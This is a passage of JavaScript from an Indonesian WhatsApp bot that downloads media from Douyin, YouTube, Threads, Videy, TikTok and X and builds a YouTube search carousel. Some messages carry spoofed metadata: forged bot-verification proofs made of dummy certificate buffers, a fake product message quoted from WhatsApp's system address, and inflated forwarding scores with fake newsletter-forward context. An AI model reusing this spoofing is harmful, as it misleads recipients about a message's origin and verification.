        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴠɪᴅᴇᴏ ᴅᴏᴜʏɪɴ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴅᴏᴜʏɪɴ ʜᴛᴛᴘꜱ://ᴡᴡᴡ.ᴅᴏᴜʏɪɴ.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ/ʜᴛᴛᴘꜱ.', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/downloader/douyin?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const data = response.data.data
            const downloads = data.downloads || []
            if (downloads.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴍᴇᴅɪᴀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅᴀʀɪ ʟɪɴᴋ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            let douyinText = `> 乂 *𝗗𝗢𝗨𝗬𝗜𝗡\n\n`
            if (data.title) {
              douyinText += `╭─[ ✦ *ᴄᴀᴘᴛɪᴏɴ* ]\n│ ${data.title.split('\n').join('\n│ ')}\n╰─⬣\n\n`
            }
            douyinText += `> ⬡ ᴠɪᴅᴇᴏ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴅᴀɴ ᴅɪᴋɪʀɪᴍ ꜱᴇᴄᴀʀᴀ ʟᴀɴɢꜱᴜɴɢ.`
            const primaryVideoUrl = downloads[0].url
            const videoBufferResponse = await axios.get(primaryVideoUrl, { responseType: 'arraybuffer' })
            const videoBuffer = Buffer.from(videoBufferResponse.data, 'binary')
            const mediaObjDouyin = await prepareWAMessageMedia({ video: videoBuffer }, { upload: sock.waUploadToServer })
            const buttonsDouyin = []
            downloads.forEach((dlItem) => {
              buttonsDouyin.push({
                name: 'cta_url',
                buttonParamsJson: JSON.stringify({
                  display_text: `🌐 ʟɪɴᴋ ${dlItem.quality.toUpperCase()}`,
                  url: dlItem.url,
                  merchant_url: dlItem.url
                })
              })
            })
            buttonsDouyin.push({
              name: 'cta_copy',
              buttonParamsJson: JSON.stringify({
                display_text: `📋 ᴄᴏᴘʏ ʟɪɴᴋ ᴜᴛᴀᴍᴀ`,
                id: "copy_link_douyin",
                copy_code: primaryVideoUrl
              })
            })
            const interactiveDouyin = {
              body: { text: douyinText.trim() },
              footer: { text: `✦ ᴅᴏᴜʏɪɴ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              header: {
                title: '',
                subtitle: '',
                hasMediaAttachment: true,
                videoMessage: mediaObjDouyin.videoMessage
              },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  limited_time_offer: {
                    text: `📥 ᴅᴏᴡɴʟᴏᴀᴅ ʙᴇʀʜᴀꜱɪʟ - ᴅᴏᴜʏɪɴ ᴠɪᴅᴇᴏ`,
                    url: primaryVideoUrl,
                    copy_code: `DOUYIN-DOWNLOAD`,
                    expiration_time: Date.now() + 86400000
                  }
                }),
                buttons: buttonsDouyin.slice(0, 5)
              }
            }
            const msgDouyin = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveDouyin
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgDouyin.message, { messageId: msgDouyin.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ YTMP3 ] -----------------------\\

      case 'ytmp3': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ʏᴏᴜᴛᴜʙᴇ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʏᴛᴍᴘ3 ʜᴛᴛᴘꜱ://ʏᴏᴜᴛᴜ.ʙᴇ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ.', msg)
        try {
          await reply(sock, jid, '> ⏳ ꜱᴇᴅᴀɴɢ ᴍᴇɴɢᴀᴍʙɪʟ ɪɴꜰᴏ ᴠɪᴅᴇᴏ...', msg)
          const _ytInfoRes = await axios.get(
            `https://api.nexray.eu.cc/downloader/ytmp3?url=${encodeURIComponent(text.trim())}`,
            { timeout: 30000 }
          )
          if (!_ytInfoRes.data?.status || !_ytInfoRes.data?.result) throw new Error('API gagal ambil info')
          const _ytMeta = _ytInfoRes.data.result

          const _ytDurMin = Math.floor(_ytMeta.duration / 60)
          const _ytDurSec = String(_ytMeta.duration % 60).padStart(2, '0')
          const _ytDurFmt = `${_ytDurMin}:${_ytDurSec}`

          const _ytInfoText = `> 乂 *ʏᴛᴍᴘ3\n\n╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴠɪᴅᴇᴏ* ]\n│ ⬡ ᴊᴜᴅᴜʟ : ${_ytMeta.title}\n│ ⬡ ᴅᴜʀᴀꜱɪ : \`${_ytDurFmt}\`\n╰─⬣\n\n> ⬡ ᴘɪʟɪʜ ꜰᴏʀᴍᴀᴛ ᴅᴀɴ ᴋᴜᴀʟɪᴛᴀꜱ:`

          const _ytSections = [
            {
              title: '🎵 𝗳𝗼𝗿𝗺𝗮𝘁 𝗮𝘂𝗱𝗶𝗼',
              highlight_label: 'ᴀᴜᴅɪᴏ',
              rows: [
                { title: '🎧 𝗠𝗣𝟯', id: `${config.prefix}ytdl ${text.trim()} | mp3`, description: '𝗱𝗼𝘄𝗻𝗹𝗼𝗮𝗱 𝗳𝗼𝗿𝗺𝗮𝘁 𝗮𝘂𝗱𝗶𝗼 𝗠𝗣𝟯' }
              ]
            },
            {
              title: '🎬 𝗳𝗼𝗿𝗺𝗮𝘁 𝘃𝗶𝗱𝗲𝗼',
              highlight_label: 'ᴠɪᴅᴇᴏ',
              rows: [
                { title: '📹 𝗠𝗣𝟰 — 𝟭𝟬𝟴𝟬𝗽', id: `${config.prefix}ytdl ${text.trim()} | mp4 | 1080`, description: '𝗸𝘂𝗮𝗹𝗶𝘁𝗮𝘀 𝗳𝘂𝗹𝗹 𝗛𝗗' },
                { title: '📹 𝗠𝗣𝟰 — 𝟳𝟮𝟬𝗽',  id: `${config.prefix}ytdl ${text.trim()} | mp4 | 720`,  description: '𝗸𝘂𝗮𝗹𝗶𝘁𝗮𝘀 𝗛𝗗' },
                { title: '📹 𝗠𝗣𝟰 — 𝟰𝟴𝟬𝗽',  id: `${config.prefix}ytdl ${text.trim()} | mp4 | 480`,  description: '𝗸𝘂𝗮𝗹𝗶𝘁𝗮𝘀 𝗦𝗗' },
                { title: '📹 𝗠𝗣𝟰 — 𝟯𝟲𝟬𝗽',  id: `${config.prefix}ytdl ${text.trim()} | mp4 | 360`,  description: '𝗸𝘂𝗮𝗹𝗶𝘁𝗮𝘀 𝗿𝗲𝗻𝗱𝗮𝗵' }
              ]
            }
          ]

          await sock.sendMessage(jid, {
            text: _ytInfoText,
            offerText: '🎵 ᴘɪʟɪʜ ꜰᴏʀᴍᴀᴛ',
            offerUrl: `https://youtu.be/${text.trim()}`,
            offerExpiration: Date.now() + 3600000,
            nativeFlow: [{
              sections: _ytSections,
              text: '🎬 ᴘɪʟɪʜ ꜰᴏʀᴍᴀᴛ & ᴋᴜᴀʟɪᴛᴀꜱ'
            }]
          }, { quoted: msg })
        } catch (e) {
          console.error('[ytmp3]', e.message)
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴀᴍʙɪʟ ɪɴꜰᴏ ᴠɪᴅᴇᴏ.\n> ⬡ ${e.message}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ YTMP3DL / YTDL ] -----------------------\\

      case 'ytmp3dl':
      case 'ytdl': {

        const _ytdlParts = text.split('|').map(s => s.trim())
        const _ytdlUrl   = _ytdlParts[0]
        const _ytdlFmt   = (_ytdlParts[1] || 'mp3').toLowerCase()
        const _ytdlRes   = _ytdlParts[2] || '720'

        if (!_ytdlUrl) return reply(sock, jid, '> ⬣ ᴘᴇʀɪɴᴛᴀʜ ɪɴɪ ᴅɪɢᴜɴᴀᴋᴀɴ ᴏᴛᴏᴍᴀᴛɪꜱ ʟᴇᴡᴀᴛ ᴛᴏᴍʙᴏʟ.', msg)
        try {
          await reply(sock, jid, `> ⏳ ꜱᴇᴅᴀɴɢ ᴍᴇɴᴅᴏᴡɴʟᴏᴀᴅ ${_ytdlFmt.toUpperCase()}${_ytdlFmt === 'mp4' ? ' ' + _ytdlRes + 'ᴘ' : ''}...`, msg)

          let _ytdlFileUrl
          let _ytdlTitle

          if (_ytdlFmt === 'mp4') {
            const _mp4Res = await axios.get(
              `https://api.nexray.eu.cc/downloader/v1/ytmp4?url=${encodeURIComponent(_ytdlUrl)}&resolusi=${_ytdlRes}`,
              { timeout: 120000 }
            )
            if (!_mp4Res.data?.status || !_mp4Res.data?.result?.url) throw new Error(_mp4Res.data?.message || 'API MP4 gagal')
            _ytdlFileUrl = _mp4Res.data.result.url
            _ytdlTitle   = _mp4Res.data.result.title
          } else {
            const _mp3Res = await axios.get(
              `https://api.nexray.eu.cc/downloader/ytmp3?url=${encodeURIComponent(_ytdlUrl)}`,
              { timeout: 120000 }
            )
            if (!_mp3Res.data?.status || !_mp3Res.data?.result?.url) throw new Error(_mp3Res.data?.message || 'API MP3 gagal')
            _ytdlFileUrl = _mp3Res.data.result.url
            _ytdlTitle   = _mp3Res.data.result.title
          }


          if (_ytdlFmt === 'mp4') {
            await sock.sendMessage(jid, {
              video: { url: _ytdlFileUrl },
              caption: `> 乂 *ʏᴛᴍᴘ4\n> ⬡ ${_ytdlTitle}`,
              mimetype: 'video/mp4',
              contextInfo: {
                isForwarded: true, forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 }
              }
            }, { quoted: msg })
          } else {
            await sock.sendMessage(jid, {
              audio: { url: _ytdlFileUrl },
              mimetype: 'audio/mpeg',
              ptt: false,
              contextInfo: {
                isForwarded: true, forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 }
              }
            }, { quoted: msg })
          }
        } catch (e) {
          console.error('[ytdl]', e.message)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ɢᴀɢᴀʟ ᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ${e.message}`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ THREADS / THREADSDL ] -----------------------\\

            case 'threads':
      case 'threadsdl': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴛʜʀᴇᴀᴅꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛʜʀᴇᴀᴅꜱ ʜᴛᴛᴘꜱ://ᴡᴡᴡ.ᴛʜʀᴇᴀᴅꜱ.ɴᴇᴛ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)
        try {
          const responApiThreads = await axios.get(`https://api.cuki.biz.id/api/downloader/threads?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (responApiThreads.data && responApiThreads.data.statusCode === 200 && responApiThreads.data.success) {
            const dataHasilThreads = responApiThreads.data.data
            const daftarTautanMediaThreads = dataHasilThreads.download_links || []
            if (daftarTautanMediaThreads.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴍᴇᴅɪᴀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅᴀʀɪ ʟɪɴᴋ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            let teksInformasiThreads = `> 乂 *ᴛʜʀᴇᴀᴅꜱ\n\n`
            teksInformasiThreads += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ* ]\n`
            teksInformasiThreads += `│ ⬡ ᴛᴏᴛᴀʟ ᴍᴇᴅɪᴀ : \`${dataHasilThreads.total_media}\`\n`
            teksInformasiThreads += `│ ⬡ ꜱᴜᴍʙᴇʀ : ${dataHasilThreads.original_url}\n`
            teksInformasiThreads += `╰─⬣\n\n`
            teksInformasiThreads += `> ⬡ ᴍᴇᴅɪᴀ ꜱᴇᴅᴀɴɢ ᴅɪᴘʀᴏꜱᴇꜱ ᴅᴀɴ ᴀᴋᴀɴ ᴅɪᴋɪʀɪᴍ ꜱᴇᴄᴀʀᴀ ʙᴇʀᴜʀᴜᴛᴀɴ.`
            await reply(sock, jid, teksInformasiThreads.trim(), msg)
            const batasMaksimalKirimThreads = daftarTautanMediaThreads.length > 10 ? 10 : daftarTautanMediaThreads.length
            for (let indeksTautanThreads = 0; indeksTautanThreads < batasMaksimalKirimThreads; indeksTautanThreads++) {
              const tautanMediaSekarangThreads = daftarTautanMediaThreads[indeksTautanThreads]
              const responBufferMediaThreads = await axios.get(tautanMediaSekarangThreads, { responseType: 'arraybuffer' })
              const tipeKontenMediaThreads = responBufferMediaThreads.headers['content-type'] || 'image/jpeg'
              const bufferMediaSiapKirimThreads = Buffer.from(responBufferMediaThreads.data, 'binary')
              if (tipeKontenMediaThreads.includes('video') || tipeKontenMediaThreads.includes('mp4')) {
                await sock.sendMessage(jid, {
                  video: bufferMediaSiapKirimThreads,
                  caption: `> ⬡ ᴍᴇᴅɪᴀ ᴋᴇ-${indeksTautanThreads + 1} ᴅᴀʀɪ ${dataHasilThreads.total_media}`,
                  contextInfo: {
                    isForwarded: true,
                    forwardingScore: 9999999,
                    forwardedNewsletterMessageInfo: {
                      newsletterJid: config.channelId,
                      newsletterName: config.channelName,
                      serverMessageId: 143
                    }
                  }
                }, { quoted: msg })
              } else {
                await sock.sendMessage(jid, {
                  image: bufferMediaSiapKirimThreads,
                  caption: `> ⬡ ᴍᴇᴅɪᴀ ᴋᴇ-${indeksTautanThreads + 1} ᴅᴀʀɪ ${dataHasilThreads.total_media}`,
                  contextInfo: {
                    isForwarded: true,
                    forwardingScore: 9999999,
                    forwardedNewsletterMessageInfo: {
                      newsletterJid: config.channelId,
                      newsletterName: config.channelName,
                      serverMessageId: 143
                    }
                  }
                }, { quoted: msg })
              }
              await new Promise(waktuJedaThreads => setTimeout(waktuJedaThreads, 1500))
            }
            if (daftarTautanMediaThreads.length > 10) {
              await reply(sock, jid, `> ⬣ ᴘᴇɴɢɪʀɪᴍᴀɴ ᴅɪʙᴀᴛᴀꜱɪ 10 ᴍᴇᴅɪᴀ ᴜɴᴛᴜᴋ ᴍᴇɴɢʜɪɴᴅᴀʀɪ ꜱᴘᴀᴍ.`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorUnduhThreads) {
          console.error(errorUnduhThreads)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ VIDEY ] -----------------------\\

            case 'videy': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴠɪᴅᴇʏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴠɪᴅᴇʏ ʜᴛᴛᴘꜱ://ᴠɪᴅᴇʏ.ᴄᴏ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ/ʜᴛᴛᴘꜱ.', msg)
        try {
          const responApiVidey = await axios.get(`https://api.cuki.biz.id/api/downloader/videy?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (responApiVidey.data && responApiVidey.data.statusCode === 200) {
            const dataVidey = responApiVidey.data.results
            let teksInformasiVidey = `> 乂 *𝗩𝗜𝗗𝗘𝗬\n\n`
            teksInformasiVidey += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴠɪᴅᴇᴏ* ]\n`
            teksInformasiVidey += `│ ⬡ ɪᴅ : \`${dataVidey.id}\`\n`
            teksInformasiVidey += `│ ⬡ ᴜᴋᴜʀᴀɴ : \`${dataVidey.size}\`\n`
            teksInformasiVidey += `│ ⬡ ᴛɪᴘᴇ : \`${dataVidey.mime_type}\`\n`
            teksInformasiVidey += `╰─⬣\n\n`
            teksInformasiVidey += `> ⬡ ᴠɪᴅᴇᴏ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴅᴀɴ ᴅɪᴋɪʀɪᴍ ꜱᴇᴄᴀʀᴀ ʟᴀɴɢꜱᴜɴɢ.`
            const tautanLangsungVidey = dataVidey.direct_link
            const responBufferVidey = await axios.get(tautanLangsungVidey, { responseType: 'arraybuffer' })
            const bufferVideySiapKirim = Buffer.from(responBufferVidey.data, 'binary')
            const objekMediaVidey = await prepareWAMessageMedia({ video: bufferVideySiapKirim }, { upload: sock.waUploadToServer })
            const pesanInteraktifVidey = {
              body: { text: teksInformasiVidey.trim() },
              footer: { text: `✦ ᴠɪᴅᴇʏ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              header: {
                title: '',
                subtitle: '',
                hasMediaAttachment: true,
                videoMessage: objekMediaVidey.videoMessage
              },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🌐 ʙᴜᴋᴀ ʟɪɴᴋ ᴀꜱʟɪ`,
                      url: text.trim(),
                      merchant_url: text.trim()
                    })
                  },
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `📋 ᴄᴏᴘʏ ʟɪɴᴋ ᴠɪᴅᴇᴏ`,
                      id: "copy_link_videy",
                      copy_code: tautanLangsungVidey
                    })
                  }
                ]
              }
            }
            const pesanKirimVidey = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifVidey
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimVidey.message, { messageId: pesanKirimVidey.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorVidey) {
          console.error(errorVidey)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TTMUSIC / TIKTOKMUSIC ] -----------------------\\

      case 'ttmusic':
      case 'tiktokmusic': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴛɪᴋᴛᴏᴋ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴀᴍʙɪʟ ᴍᴜꜱɪᴋɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴛᴍᴜꜱɪᴄ ʜᴛᴛᴘꜱ://ᴠᴛ.ᴛɪᴋᴛᴏᴋ.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ/ʜᴛᴛᴘꜱ.', msg)
        try {
          const responApiTiktokMusic = await axios.get(`https://api.cuki.biz.id/api/downloader/tiktok-music?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (responApiTiktokMusic.data && responApiTiktokMusic.data.statusCode === 200 && responApiTiktokMusic.data.success) {
            const dataTiktokMusic = responApiTiktokMusic.data.results
            const tautanAudioTiktok = dataTiktokMusic.url
            const responBufferTiktokMusic = await axios.get(tautanAudioTiktok, { responseType: 'arraybuffer' })
            const bufferTiktokMusicSiapKirim = Buffer.from(responBufferTiktokMusic.data, 'binary')
            await sock.sendMessage(jid, {
              audio: bufferTiktokMusicSiapKirim,
              mimetype: 'audio/mpeg',
              ptt: false,
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: msg })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorTiktokMusic) {
          console.error(errorTiktokMusic)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ YTS / YTSEARCH ] -----------------------\\

      case 'yts':
      case 'ytsearch': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴜᴇʀɪ ᴘᴇɴᴄᴀʀɪᴀɴ ʏᴏᴜᴛᴜʙᴇ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʏᴛꜱ ꜱᴄ ʙᴏᴛ`', msg)
        try {
          const query = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/s/youtube?query=${encodeURIComponent(query)}`)

          if (!res.data || !res.data.status || !res.data.data || res.data.data.length === 0) {
            return reply(sock, jid, '> ⬣ ɢᴀᴍʙᴀʀ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const results = res.data.data.filter(item => item.type === 'video').slice(0, 4)
          if (results.length === 0) {
            return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʜᴀꜱɪʟ ᴠɪᴅᴇᴏ ʏᴀɴɢ ᴠᴀʟɪᴅ.', msg)
          }

          const cards = results.map((video, index) => {
            let cardText = `╭─[ ✦ *ᴠɪᴅᴇᴏ ${index + 1}* ]\n`
            cardText += `│ ⬡ ᴊᴜᴅᴜʟ : *${video.title}*\n`
            cardText += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${video.timestamp}\`\n`
            cardText += `│ ⬡ ᴠɪᴇᴡꜱ : \`${video.views.toLocaleString('id-ID')}\`\n`
            cardText += `│ ⬡ ʀɪʟɪꜱ : \`${video.ago}\`\n`
            cardText += `│ ⬡ ᴄʜᴀɴɴᴇʟ : \`${video.author.name}\`\n`
            cardText += `╰─⬣`

            return {
              body: { text: cardText },
              footer: { text: '𝗘𝗟𝗬𝗡𝗡 𝗔𝗜' },
              header: {
                hasMediaAttachment: true,
                imageMessage: { url: video.thumbnail || video.image }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'quick_reply',
                    buttonParamsJson: JSON.stringify({
                      display_text: '⏭️ NEXT SEARCH',
                      id: `${prefix}yts ${query}`
                    })
                  },
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: '📺 TONTON',
                      url: video.url
                    })
                  }
                ]
              }
            }
          })

          const productQuoted = {
            key: {
              fromMe: false,
              participant: '0@s.whatsapp.net',
              remoteJid: jid
            },
            message: {
              productMessage: {
                product: {
                  productId: "999999999999999",
                  title: "𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 — 𝗬𝗢𝗨𝗧𝗨𝗕𝗘",
                  description: `𝗥𝗲𝘀𝘂𝗹𝘁 𝗳𝗼𝗿 "${query}"`,
                  currencyCode: "IDR",
                  priceAmount1000: 0,
                  retailerId: "ELYNN_AI_YOUTUBE_CAROUSEL",
                  url: `https://youtube.com/results?search_query=${encodeURIComponent(query)}`,
                  productImageCount: 0,
                  firstImageId: ""
                },
                businessOwnerJid: "0@s.whatsapp.net"
              }
            }
          }

          const carouselMsg = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: {
                  deviceListMetadata: {},
                  deviceListMetadataVersion: 2,
                  botMetadata: {
                    verificationMetadata: {
                      proofs: [
                        {
                          certificateChain: [
                            Buffer.alloc(685, 48),
                            Buffer.alloc(892, 48)
                          ],
                          version: 1,
                          useCase: 1,
                          signature: Buffer.alloc(64, 1)
                        }
                      ]
                    }
                  }
                },
                interactiveMessage: {
                  body: { text: `> 乂 *ʏᴏᴜᴛᴜʙᴇ ꜱᴇᴀʀᴄʜ*\n> ⬡ ʜᴀꜱɪʟ ᴘᴇɴᴄᴀʀɪᴀɴ ᴜɴᴛᴜᴋ: \`${query}\` (ɢᴇꜱᴇʀ ᴋᴇ ꜱᴀᴍᴘɪɴɢ)` },
                  footer: { text: '𝗘𝗟𝗬𝗡𝗡 𝗔𝗜' },
                  carouselMessage: {
                    cards: cards
                  }
                }
              }
            }
          }, { quoted: productQuoted })

          await sock.relayMessage(jid, carouselMsg.message, { messageId: carouselMsg.key.id })
        } catch (errorYts) {
          console.error(errorYts)
          return reply(sock, jid, '> ❌ ᴛᴇʀᴊᴀᴅɪ ᴋᴇꜱᴀʟᴀʜᴀɴ ᴘᴀᴅᴀ ꜱɪꜱᴛᴇᴍ ᴘᴇɴᴄᴀʀɪᴀɴ ʏᴏᴜᴛᴜʙᴇ.', msg)
        }
        break
      }

      //---------------------[ X / TWITTER ] -----------------------\\

      case 'x':
      case 'twitter': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴛᴡɪᴛᴛᴇʀ / x.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.x ʜᴛᴛᴘꜱ://x.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)
        try {
          const responApiX = await axios.get(`https://api.cuki.biz.id/api/downloader/x?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
